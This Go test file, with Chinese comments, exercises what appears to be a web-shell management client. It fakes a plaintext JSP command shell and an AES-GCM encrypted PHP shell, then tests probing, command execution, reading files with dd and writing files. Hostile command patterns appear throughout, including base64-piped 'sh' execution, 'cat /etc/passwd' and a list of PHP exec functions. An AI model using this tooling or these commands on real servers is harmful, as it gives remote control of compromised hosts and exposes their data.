package session

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
)

// ---------------- 明文 JSP 命令马模拟 ----------------

type fakeShellState struct {
	mu     sync.Mutex
	files  map[string][]byte
	writes map[string][]byte
}

func newFakeShell(t *testing.T) (*httptest.Server, *fakeShellState) {
	t.Helper()
	st := &fakeShellState{files: map[string][]byte{"/tmp/test.txt": []byte("hello world")}, writes: map[string][]byte{}}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		cmd := r.FormValue("cmd")
		fmt.Fprint(w, "<html>prefix\n"+runFakeShell(cmd, st)+"\nsuffix</html>")
	}))
	t.Cleanup(srv.Close)
	return srv, st
}

// runFakeShell 模拟 sh 的命令回显马：识别探针/哨兵包装/dd/写文件/scriptDrop。
func runFakeShell(cmd string, st *fakeShellState) string {
	// probeEcho: echo START$((40+2))END 2>&1
	if i := strings.Index(cmd, "$((40+2))"); i >= 8 {
		start := cmd[i-8 : i]
		end := cmd[i+len("$((40+2))"):]
		if len(end) >= 12 {
			end = end[:12]
		}
		return start + "42" + end
	}
	// execSh: echo START; CMD 2>&1; echo END
	if strings.HasPrefix(cmd, "echo ") {
		rest := cmd[len("echo "):]
		semi := strings.Index(rest, "; ")
		if semi > 0 {
			start := rest[:semi]
			tail := rest[semi+2:]
			last := strings.LastIndex(tail, "; echo ")
			if last >= 0 {
				inner := strings.TrimSuffix(tail[:last], " 2>&1")
				end := tail[last+len("; echo "):]
				return start + runFakeInner(inner, st) + end
			}
		}
	}
	return runFakeInner(cmd, st)
}

func runFakeInner(inner string, st *fakeShellState) string {
	inner = strings.TrimSpace(inner)
	if strings.HasPrefix(inner, "echo ") && strings.Contains(inner, "| base64 -d | sh") {
		b64 := strings.TrimSpace(strings.TrimSuffix(strings.TrimPrefix(inner, "echo "), "| base64 -d | sh"))
		if raw, err := base64.StdEncoding.DecodeString(b64); err == nil {
			return runFakeInner(string(raw), st)
		}
		return ""
	}
	if i := strings.Index(inner, "dd if='"); i >= 0 {
		rest := inner[i+len("dd if='"):]
		j := strings.Index(rest, "'")
		if j >= 0 {
			path := rest[:j]
			st.mu.Lock()
			data := st.files[path]
			st.mu.Unlock()
			return base64.StdEncoding.EncodeToString(data)
		}
	}
	if strings.HasPrefix(inner, "echo ") && strings.Contains(inner, "| base64 -d ") {
		rest := strings.TrimPrefix(inner, "echo ")
		sep := strings.Index(rest, " | base64 -d ")
		if sep > 0 {
			b64 := strings.TrimSpace(rest[:sep])
			op := rest[sep+len(" | base64 -d "):]
			target := strings.TrimSpace(strings.TrimLeft(op, ">"))
			if strings.HasPrefix(target, ">") {
				target = strings.TrimSpace(strings.TrimPrefix(target, ">"))
			}
			target = strings.Trim(target, "'")
			if raw, err := base64.StdEncoding.DecodeString(b64); err == nil {
				st.mu.Lock()
				if strings.HasPrefix(op, ">>") {
					st.writes[target] = append(st.writes[target], raw...)
				} else {
					st.writes[target] = append([]byte(nil), raw...)
				}
				st.mu.Unlock()
			}
			return ""
		}
	}
	switch inner {
	case "id":
		return "uid=0(root) gid=0(root) groups=0(root)"
	case "whoami":
		return "www-data"
	case `cat "/etc/passwd"`:
		return "root:x:0:0:root:/root:/bin/bash"
	case "pwd":
		return "/var/www/html"
	}
	return ""
}

func TestJSPProbeExecReadWrite(t *testing.T) {
	srv, st := newFakeShell(t)
	ctx := context.Background()
	d, info, err := ProbeWithOptions(ctx, srv.URL+"/shell.jsp", "", "jsp", ProbeOptions{})
	if err != nil {
		t.Fatalf("probe jsp: %v", err)
	}
	if info.Kind != "http_jsp" || d.Kind() != "http_jsp" {
		t.Fatalf("kind = %q / %q", info.Kind, d.Kind())
	}
	if err := d.Test(ctx); err != nil {
		t.Fatalf("Test: %v", err)
	}

	// 简单命令
	out, stderr, err := d.Exec(ctx, "id", 5*time.Second)
	if err != nil {
		t.Fatalf("Exec(id): %v", err)
	}
	if !strings.Contains(out, "uid=0(root)") || stderr != "" {
		t.Fatalf("Exec(id) = %q, %q", out, stderr)
	}

	// 含引号命令必须走 scriptDrop 且仍能执行
	out, _, err = d.Exec(ctx, `cat "/etc/passwd"`, 5*time.Second)
	if err != nil {
		t.Fatalf("Exec(scriptDrop): %v", err)
	}
	if !strings.Contains(out, "/bin/bash") {
		t.Fatalf("scriptDrop 执行结果异常: %q", out)
	}

	// 读文件（dd 分块）
	data, err := d.ReadFile(ctx, "/tmp/test.txt")
	if err != nil {
		t.Fatalf("ReadFile: %v", err)
	}
	if string(data) != "hello world" {
		t.Fatalf("ReadFile = %q", data)
	}

	// 写文件（echo b64 | base64 -d > path）
	if err := d.WriteFile(ctx, "/tmp/out.txt", []byte("pwned")); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}
	st.mu.Lock()
	got := string(st.writes["/tmp/out.txt"])
	st.mu.Unlock()
	if got != "pwned" {
		t.Fatalf("WriteFile 落盘 = %q", got)
	}
}

func TestJSPProbeRejectsPlainGarbage(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "<html>404 not found</html>")
	}))
	defer srv.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if _, _, err := ProbeWithOptions(ctx, srv.URL, "", "jsp", ProbeOptions{}); err == nil {
		t.Fatal("无哨兵回显不应探测成功")
	}
}

// ---------------- 加密马模拟 ----------------

func newEncShellServer(t *testing.T, key []byte) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(io.LimitReader(r.Body, 8<<20))
		blob, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(body)))
		if err != nil {
			http.Error(w, "bad b64", http.StatusBadRequest)
			return
		}
		pt, err := encDecrypt(key, "gcm", blob)
		if err != nil {
			http.Error(w, "decrypt failed", http.StatusForbidden)
			return
		}
		frame, err := encUnframe(pt)
		if err != nil {
			http.Error(w, "bad frame", http.StatusForbidden)
			return
		}
		var req encRequest
		if err := json.Unmarshal(frame, &req); err != nil {
			http.Error(w, "bad json", http.StatusBadRequest)
			return
		}
		resp := encResponse{OK: true, Mode: "gcm"}
		switch req.Op {
		case "probe":
			resp.Out = req.S
		case "exec":
			code, _ := base64.StdEncoding.DecodeString(req.Code)
			resp.Out = base64.StdEncoding.EncodeToString([]byte(fakePHPExec(string(code))))
		default:
			resp.OK, resp.Err = false, "未知 op"
		}
		out, _ := json.Marshal(resp)
		sealed, err := encCrypt(key, "gcm", encFrame(out))
		if err != nil {
			http.Error(w, "encrypt failed", http.StatusInternalServerError)
			return
		}
		fmt.Fprint(w, base64.StdEncoding.EncodeToString(sealed))
	}))
	t.Cleanup(srv.Close)
	return srv
}

func phpSentinelValues(code string) (start, end string) {
	if i := strings.Index(code, `echo "`); i >= 0 {
		rest := code[i+len(`echo "`):]
		if j := strings.Index(rest, `"`); j > 0 {
			start = rest[:j]
		}
	}
	if i := strings.LastIndex(code, `echo "`); i >= 0 {
		rest := code[i+len(`echo "`):]
		rest = strings.TrimPrefix(rest, `\n`)
		if j := strings.Index(rest, `"`); j > 0 {
			end = rest[:j]
		}
	}
	return
}

// fakePHPExec 只实现测试用到的两种 PHP payload，返回哨兵包裹的输出。
func fakePHPExec(code string) string {
	start, end := phpSentinelValues(code)
	switch {
	case strings.Contains(code, "foreach(array(") && strings.Contains(code, "EXECRUN"):
		return start + "exec,shell_exec,system,passthru,EXECRUN," + end
	case strings.Contains(code, `$c=base64_decode("`):
		rest := code[strings.Index(code, `$c=base64_decode("`)+len(`$c=base64_decode("`):]
		j := strings.Index(rest, `"`)
		if j < 0 {
			return "NOFUNC"
		}
		raw, err := base64.StdEncoding.DecodeString(rest[:j])
		if err != nil {
			return "NOFUNC"
		}
		cmd := strings.TrimSpace(string(raw))
		if strings.HasPrefix(cmd, "echo ") && strings.Contains(cmd, "| base64 -d | sh") {
			b := strings.TrimSuffix(strings.TrimPrefix(cmd, "echo "), "| base64 -d | sh")
			if dec, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(b)); derr == nil {
				cmd = strings.TrimSpace(string(dec))
			}
		}
		out := "www-data"
		if cmd == "id" {
			out = "uid=0(root) gid=0(root)"
		}
		return start + out + "\n" + end
	}
	return start + "NOFUNC" + end
}

func TestProbeEncAndExec(t *testing.T) {
	gen, err := GenerateShell("php", false, "")
	if err != nil {
		t.Fatalf("GenerateShell: %v", err)
	}
	key, _ := base64.StdEncoding.DecodeString(gen.KeyB64)
	srv := newEncShellServer(t, key)
	ctx := context.Background()

	d, info, err := ProbeEnc(ctx, srv.URL+"/x.php", "phpenc", gen.KeyB64)
	if err != nil {
		t.Fatalf("ProbeEnc: %v", err)
	}
	if info.Lang != "phpenc" || info.Kind != "http_phpenc" {
		t.Fatalf("ProbeInfo = %+v", info)
	}
	if len(info.Funcs) == 0 || info.ExecBlocked {
		t.Fatalf("PHP 能力探测异常: %+v", info)
	}
	if mode := d.Secret().EncMode; mode != "gcm" {
		t.Fatalf("加密模式未锁存为 gcm: %q", mode)
	}

	out, _, err := d.Exec(ctx, "id", 5*time.Second)
	if err != nil {
		t.Fatalf("enc Exec: %v", err)
	}
	if !strings.Contains(out, "uid=0(root)") {
		t.Fatalf("enc Exec 输出异常: %q", out)
	}

	// 含引号命令走 scriptDrop（仍是同一条加密通道）
	out, _, err = d.Exec(ctx, `cat "/etc/passwd"`, 5*time.Second)
	if err != nil {
		t.Fatalf("enc Exec(scriptDrop): %v", err)
	}
	if !strings.Contains(out, "www-data") && !strings.Contains(out, "uid=0") {
		t.Fatalf("enc Exec(scriptDrop) 输出异常: %q", out)
	}

	// Secret 往返：密钥与模式可用于重启恢复
	sec := d.Secret()
	restored, err := RestoreHTTPShell(9, sec)
	if err != nil {
		t.Fatalf("RestoreHTTPShell(enc): %v", err)
	}
	if restored.Secret().Key != gen.KeyB64 || restored.Secret().EncMode != "gcm" {
		t.Fatalf("加密会话恢复参数不一致: %+v", restored.Secret())
	}
}

func TestProbeEncRejectsWrongKey(t *testing.T) {
	gen, _ := GenerateShell("php", false, "")
	key, _ := base64.StdEncoding.DecodeString(gen.KeyB64)
	srv := newEncShellServer(t, key)
	wrong := make([]byte, 32)
	for i := range wrong {
		wrong[i] = 0x11
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	if _, _, err := ProbeEnc(ctx, srv.URL, "phpenc", base64.StdEncoding.EncodeToString(wrong)); err == nil {
		t.Fatal("错误密钥不应探测成功")
	}
}

func TestNewEncShellValidation(t *testing.T) {
	if _, err := NewEncShell("http://x/a.php", "phpenc", "short"); err == nil {
		t.Fatal("非 32B 密钥应报错")
	}
	key := base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{1}, 32))
	s, err := NewEncShell("http://x/a.php", "phpenc", key)
	if err != nil {
		t.Fatal(err)
	}
	if s.Kind() != "http_phpenc" || s.Lang() != "php" {
		t.Fatalf("加密会话构造异常: %s %s", s.Kind(), s.Lang())
	}
}
